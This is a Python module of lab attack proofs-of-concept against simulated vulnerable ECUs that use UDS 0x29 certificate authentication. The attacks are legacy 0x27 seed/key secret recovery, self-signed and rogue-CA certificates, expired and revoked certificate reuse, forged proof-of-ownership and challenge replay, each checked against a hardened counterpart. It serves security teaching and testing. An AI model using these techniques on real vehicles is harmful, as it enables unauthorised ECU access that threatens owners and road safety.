"""Attack PoCs for the UDS 0x29 APCE lab — run only against the simulated,
intentionally vulnerable ECU profiles. Every function talks to the in-process
VirtualBus; nothing here touches a real vehicle or ECU.

Attacks map 1:1 to a ``VulnerabilityProfile`` switch:

    legacy_0x27_seed_key_recovery   -> pre-0x29 design weakness (LegacySeedKeyECU)
    self_signed_role_escalation     -> VulnerabilityProfile.skip_chain_of_trust
    foreign_ca_certificate          -> VulnerabilityProfile.skip_chain_of_trust
    expired_certificate_reuse       -> VulnerabilityProfile.skip_validity_check
    revoked_certificate_reuse       -> VulnerabilityProfile.skip_revocation_check
    forged_proof_of_ownership       -> VulnerabilityProfile.skip_ownership_verification
    static_challenge_replay         -> VulnerabilityProfile.static_challenge
"""

from __future__ import annotations

import os
from dataclasses import dataclass, field
from datetime import timedelta
from typing import Optional

from . import codec
from .codec import parse_request, parse_response
from .constants import SID, AuthReturn, Role
from .ecu import VulnerabilityProfile
from .lab_pki import LabPKI, make_ecu
from .legacy_0x27 import LegacySeedKeyECU, rol32, seed_key_algorithm
from .pki import (
    CertificateBundle,
    PublicCertificate,
    issue_leaf_certificate,
    issue_self_signed_certificate,
    utcnow,
)
from .tester import APCEAuthenticationTester
from .transport import TESTER_TX_ID, Clock, VirtualBus


@dataclass
class AttackResult:
    attack_id: str
    name: str
    succeeded: bool
    summary: str
    steps: list[str] = field(default_factory=list)
    nrc: Optional[int] = None

    @property
    def verdict(self) -> str:
        if self.succeeded:
            return "SUCCEEDED (vulnerable)"
        if self.nrc is not None:
            return f"BLOCKED (NRC 0x{self.nrc:02X})"
        return "BLOCKED"


def _hex(data: Optional[bytes], limit: int = 24) -> str:
    if data is None:
        return "no response"
    text = data.hex(" ").upper()
    if len(data) > limit:
        return text[: limit * 3].rstrip() + f" … ({len(data)}B)"
    return text


def _probe_privileged_access(bus) -> tuple[bool, list[str]]:
    """Try OEM-level operations and report whether the ECU lets them through."""
    steps: list[str] = []
    resp = bus.request(codec.write_did(0xC000, b"ATTACKER-CALIBRATION-DATA"))
    steps.append(f"0x2E WriteDataByIdentifier 0xC000 -> {_hex(resp)}")
    if resp is not None and resp[0] == 0x6E:
        return True, steps
    resp = bus.request(codec.request_download())
    steps.append(f"0x34 RequestDownload -> {_hex(resp)}")
    if resp is not None and resp[0] == 0x74:
        return True, steps
    return False, steps


def _certificate_attack(
    attack_id: str,
    name: str,
    bus,
    bundle: CertificateBundle,
    *,
    impact: str,
) -> AttackResult:
    steps: list[str] = []
    outcome = APCEAuthenticationTester(bus, bundle).authenticate(bidirectional=False)
    for label, detail in outcome.steps:
        steps.append(f"{label}: {detail}")
    if outcome.authenticated:
        steps.append(f"ECU granted role {outcome.role.value}")
        ok, probe_steps = _probe_privileged_access(bus)
        steps.extend(probe_steps)
        summary = (
            f"ECU accepted '{bundle.label}'. {impact}"
            if ok
            else f"ECU accepted '{bundle.label}', but privileged access was still denied"
        )
        return AttackResult(attack_id, name, ok, summary, steps)
    return AttackResult(
        attack_id,
        name,
        False,
        f"rejected: {outcome.describe()}",
        steps,
        nrc=outcome.nrc,
    )


# ---------------------------------------------------------------------------
# A. Legacy UDS 0x27 seed/key: shared-secret algorithm recovery
# ---------------------------------------------------------------------------


def attack_legacy_seed_key_recovery(bus) -> AttackResult:
    """Recover the 0x27 secret from ONE captured seed/key pair, then unlock."""
    attack_id, name = "legacy-0x27", "UDS 0x27 seed/key algorithm recovery"
    steps: list[str] = []

    # Phase 1: a legitimate tool performs a normal seed/key exchange on the bus.
    resp = bus.request(codec.security_access_request_seed(0x01))
    steps.append(f"capture 27 01 (requestSeed) -> {_hex(resp)}")
    if not resp or resp[:2] != b"\x67\x01":
        return AttackResult(attack_id, name, False, "legacy ECU did not return a seed", steps)
    seed = int.from_bytes(resp[2:6], "big")

    legitimate_key = bus.ecu.expected_key(seed).to_bytes(4, "big")
    resp = bus.request(codec.security_access_send_key(0x01, legitimate_key))
    steps.append(f"capture 27 02 (sendKey) {legitimate_key.hex().upper()} -> {_hex(resp)}")
    if not resp or resp[:2] != b"\x67\x02":
        return AttackResult(attack_id, name, False, "legitimate seed/key exchange failed", steps)

    # Phase 2: attacker recovers the shared secret from the single pair.
    recovered_secret = rol32(seed, 7) ^ int.from_bytes(legitimate_key, "big")
    steps.append(
        f"attacker: SECRET = ROL32(seed,7) XOR key = 0x{recovered_secret:08X} (one pair, zero brute force)"
    )

    # Phase 3: fresh ECU boot (new seed); unlock with a key derived from the recovered secret.
    bus.ecu.power_cycle()
    resp = bus.request(codec.security_access_request_seed(0x01))
    steps.append(f"replay 27 01 (requestSeed) -> {_hex(resp)}")
    if not resp or resp[:2] != b"\x67\x01":
        return AttackResult(attack_id, name, False, "legacy ECU did not return a new seed", steps)
    new_seed = int.from_bytes(resp[2:6], "big")

    forged_key = seed_key_algorithm(new_seed, recovered_secret).to_bytes(4, "big")
    resp = bus.request(codec.security_access_send_key(0x01, forged_key))
    steps.append(f"attacker 27 02 (sendKey) {forged_key.hex().upper()} -> {_hex(resp)}")
    if not resp or resp[:2] != b"\x67\x02":
        return AttackResult(attack_id, name, False, "recovered secret did not unlock the ECU", steps)

    steps.append("legacy security level 1 unlocked without ever seeing the secret")
    ok, probe_steps = _probe_privileged_access(bus)
    steps.extend(probe_steps)
    return AttackResult(
        attack_id,
        name,
        ok,
        "Recovered the shared 0x27 secret from one captured seed/key pair and unlocked the ECU",
        steps,
    )


# ---------------------------------------------------------------------------
# B/C/D/E. Certificate trust failures
# ---------------------------------------------------------------------------


def attack_self_signed_role_escalation(
    bus, *, role: Role = Role.OEM_ENGINEER, now=None
) -> AttackResult:
    """Attacker mints a self-signed certificate claiming an OEM role."""
    now = now or utcnow()
    bundle = issue_self_signed_certificate(
        "OEM Engineering Tester 01",
        role,
        not_before=now - timedelta(days=1),
        not_after=now + timedelta(days=30),
        serial=0xE001,
        label="attacker-self-signed",
    )
    return _certificate_attack(
        "self-signed",
        "Self-signed certificate with elevated role",
        bus,
        bundle,
        impact="A self-signed cert claiming OEM_ENGINEER was trusted.",
    )


def attack_foreign_ca_certificate(bus, rogue_ca_cert, rogue_ca_key, *, now=None) -> AttackResult:
    """Attacker issues a certificate from their own CA (not pinned in the ECU)."""
    now = now or utcnow()
    bundle = issue_leaf_certificate(
        "OEM Engineering Tester 02",
        Role.OEM_ENGINEER,
        rogue_ca_cert,
        rogue_ca_key,
        not_before=now - timedelta(days=1),
        not_after=now + timedelta(days=30),
        serial=0xE002,
        label="attacker-rogue-ca",
    )
    return _certificate_attack(
        "rogue-ca",
        "Certificate from a rogue (unpinned) CA",
        bus,
        bundle,
        impact="A certificate chaining only to the attacker's CA was trusted.",
    )


def attack_expired_certificate_reuse(bus, expired_bundle: CertificateBundle) -> AttackResult:
    return _certificate_attack(
        "expired-cert",
        "Expired tester certificate reuse",
        bus,
        expired_bundle,
        impact="An expired engineering certificate was still accepted.",
    )


def attack_revoked_certificate_reuse(bus, revoked_bundle: CertificateBundle) -> AttackResult:
    return _certificate_attack(
        "revoked-cert",
        "Revoked tester certificate reuse",
        bus,
        revoked_bundle,
        impact="A certificate listed in the CA's CRL was still accepted.",
    )


# ---------------------------------------------------------------------------
# F. Proof-of-ownership not verified (public certificate is enough)
# ---------------------------------------------------------------------------


def attack_forged_proof_of_ownership(bus, public_certificate: PublicCertificate) -> AttackResult:
    """Attacker only knows a legitimate tester's PUBLIC certificate (from a bus
    capture) and sends arbitrary proof-of-ownership bytes."""
    attack_id, name = "forged-proof", "Proof-of-ownership not verified"
    steps: list[str] = []

    challenge_client = os.urandom(16)
    resp = bus.request(codec.verify_certificate(False, public_certificate.der, challenge_client))
    parsed = parse_response(resp)
    steps.append(f"0x29 0x01 verifyCertificate (public cert '{public_certificate.label}') -> {_hex(resp)}")
    if not parsed.positive:
        return AttackResult(attack_id, name, False, f"certificate rejected: {parsed.summary()}", steps, nrc=parsed.nrc)
    if parsed.return_value != AuthReturn.CERTIFICATE_VERIFIED_OWNERSHIP_VERIFICATION_NECESSARY:
        return AttackResult(attack_id, name, False, f"unexpected return parameter 0x{parsed.return_value:02X}", steps)

    forged_proof = os.urandom(64)  # attacker has no private key: random bytes
    resp = bus.request(codec.proof_of_ownership(forged_proof))
    parsed = parse_response(resp)
    steps.append(f"0x29 0x03 proofOfOwnership (arbitrary {len(forged_proof)}B, no private key) -> {_hex(resp)}")

    if parsed.positive and parsed.return_value == AuthReturn.OWNERSHIP_VERIFIED_AUTHENTICATION_COMPLETE:
        ok, probe_steps = _probe_privileged_access(bus)
        steps.extend(probe_steps)
        return AttackResult(
            attack_id,
            name,
            ok,
            "ECU accepted arbitrary PoO bytes presented with a publicly known certificate",
            steps,
        )
    return AttackResult(
        attack_id,
        name,
        False,
        f"rejected: {parsed.summary()}",
        steps,
        nrc=parsed.nrc,
    )


# ---------------------------------------------------------------------------
# G. Static challenge -> replay of a captured proof in a new session
# ---------------------------------------------------------------------------


def attack_static_challenge_replay(bus, legit_bundle: CertificateBundle) -> AttackResult:
    attack_id, name = "nonce-replay", "Static challenge replay"
    steps: list[str] = []

    # Phase 1: legitimate tool authenticates; the attacker records the bus trace.
    outcome = APCEAuthenticationTester(bus, legit_bundle).authenticate(bidirectional=False)
    if not outcome.authenticated:
        return AttackResult(
            attack_id, name, False, f"legitimate session failed: {outcome.describe()}", steps, nrc=outcome.nrc
        )
    steps.append("phase 1: legitimate tool authenticated; its 0x29 exchange is recorded")

    verify_req = proof_req = None
    for record in bus.records:
        if record.can_id != TESTER_TX_ID or not record.data or record.data[0] != SID.AUTHENTICATION:
            continue
        if len(record.data) < 2:
            continue
        task = record.data[1] & 0x7F
        if task in (1, 2):
            verify_req = record.data
        elif task == 3:
            proof_req = record.data
    if verify_req is None or proof_req is None:
        return AttackResult(attack_id, name, False, "could not find a 0x29 exchange on the bus", steps)

    v_req = parse_request(verify_req).params
    p_req = parse_request(proof_req).params
    cert = v_req["certificate_client"]
    challenge_client = v_req["challenge_client"]
    proof = p_req["proof_of_ownership_client"]
    steps.append(
        f"captured: certificate {len(cert)}B, challengeClient {challenge_client.hex()}, proof {len(proof)}B"
    )

    # Phase 2: ECU reboots (new session). The attacker replays the captured messages.
    bus.ecu.power_cycle()
    resp = bus.request(codec.verify_certificate(False, cert, challenge_client))
    parsed = parse_response(resp)
    steps.append(f"phase 2 replay: 0x29 0x01 -> {_hex(resp)}")
    if not parsed.positive or parsed.return_value != AuthReturn.CERTIFICATE_VERIFIED_OWNERSHIP_VERIFICATION_NECESSARY:
        return AttackResult(attack_id, name, False, f"replay rejected at verifyCertificate: {parsed.summary()}", steps, nrc=parsed.nrc)

    challenge_server_2 = parsed.challenge_server or b""
    steps.append(f"challengeServer seen: {challenge_server_2.hex()}")

    resp = bus.request(codec.proof_of_ownership(proof))
    parsed = parse_response(resp)
    steps.append(f"phase 2 replay: 0x29 0x03 <captured proof> -> {_hex(resp)}")

    if parsed.positive and parsed.return_value == AuthReturn.OWNERSHIP_VERIFIED_AUTHENTICATION_COMPLETE:
        ok, probe_steps = _probe_privileged_access(bus)
        steps.extend(probe_steps)
        return AttackResult(
            attack_id,
            name,
            ok,
            "Captured proof-of-ownership accepted in a new session because the challenge was reused",
            steps,
        )
    return AttackResult(
        attack_id,
        name,
        False,
        f"rejected: {parsed.summary()}",
        steps,
        nrc=parsed.nrc,
    )


# ---------------------------------------------------------------------------
# Attack registry: one vulnerable profile per attack, plus hardened counterpart
# ---------------------------------------------------------------------------


@dataclass(frozen=True)
class AttackCase:
    attack_id: str
    name: str
    vulnerable_profile: VulnerabilityProfile


ATTACK_CASES: list[AttackCase] = [
    AttackCase("legacy-0x27", "UDS 0x27 seed/key recovery", VulnerabilityProfile()),
    AttackCase("self-signed", "Self-signed cert claiming OEM role", VulnerabilityProfile(skip_chain_of_trust=True)),
    AttackCase("rogue-ca", "Certificate from a rogue CA", VulnerabilityProfile(skip_chain_of_trust=True)),
    AttackCase("expired-cert", "Expired tester certificate", VulnerabilityProfile(skip_validity_check=True)),
    AttackCase("revoked-cert", "Revoked tester certificate", VulnerabilityProfile(skip_revocation_check=True)),
    AttackCase("forged-proof", "Forged proof-of-ownership (public cert only)",
               VulnerabilityProfile(skip_ownership_verification=True)),
    AttackCase("nonce-replay", "Static challenge replay in a new session", VulnerabilityProfile(static_challenge=True)),
]

# What the hardened ECU answers when the same attack is attempted.
HARDENED_expected_NRC = {
    "legacy-0x27": 0x11,  # serviceNotSupported: 0x27 is disabled
    "self-signed": 0x52,  # invalidChainOfTrust
    "rogue-ca": 0x52,     # invalidChainOfTrust
    "expired-cert": 0x50,  # invalidTimePeriod
    "revoked-cert": 0x57,  # invalidCertificate (CRL)
    "forged-proof": 0x58,  # ownershipVerificationFailed
    "nonce-replay": 0x58,  # ownershipVerificationFailed (fresh challenge)
}


def run_attack_case(pki: LabPKI, attack_id: str, profile: VulnerabilityProfile, clock: Clock) -> tuple[AttackResult, VirtualBus]:
    """Run one attack against a fresh ECU carrying the given vulnerability profile."""
    if attack_id == "legacy-0x27":
        legacy = LegacySeedKeyECU(now=clock)
        bus = VirtualBus(legacy, clock)
        return attack_legacy_seed_key_recovery(bus), bus

    ecu = make_ecu(pki, profile=profile, now=clock)
    bus = VirtualBus(ecu, clock)
    if attack_id == "self-signed":
        result = attack_self_signed_role_escalation(bus)
    elif attack_id == "rogue-ca":
        result = attack_foreign_ca_certificate(bus, pki.rogue_ca_cert, pki.rogue_ca_key)
    elif attack_id == "expired-cert":
        result = attack_expired_certificate_reuse(bus, pki.expired_tester)
    elif attack_id == "revoked-cert":
        result = attack_revoked_certificate_reuse(bus, pki.revoked_tester)
    elif attack_id == "forged-proof":
        result = attack_forged_proof_of_ownership(bus, pki.oem_tester.public_only())
    elif attack_id == "nonce-replay":
        result = attack_static_challenge_replay(bus, pki.oem_tester)
    else:  # pragma: no cover - internal misuse
        raise ValueError(f"unknown attack id: {attack_id}")
    return result, bus


def run_hardened_counterpart(pki: LabPKI, attack_id: str, clock: Clock) -> AttackResult:
    """Same attack against the hardened reference ECU (no flaws enabled)."""
    if attack_id == "legacy-0x27":
        # The hardened ECU simply does not implement 0x27 anymore.
        ecu = make_ecu(pki, now=clock)
        bus = VirtualBus(ecu, clock)
        resp = bus.request(codec.security_access_request_seed(0x01))
        nrc = resp[2] if resp and resp[0] == 0x7F else None
        return AttackResult(
            "legacy-0x27",
            "UDS 0x27 seed/key recovery",
            False,
            f"0x27 disabled on the 0x29 ECU (reply {_hex(resp)})",
            [f"27 01 -> {_hex(resp)}"],
            nrc=nrc,
        )
    result, _bus = run_attack_case(pki, attack_id, VulnerabilityProfile.hardened(), clock)
    return result
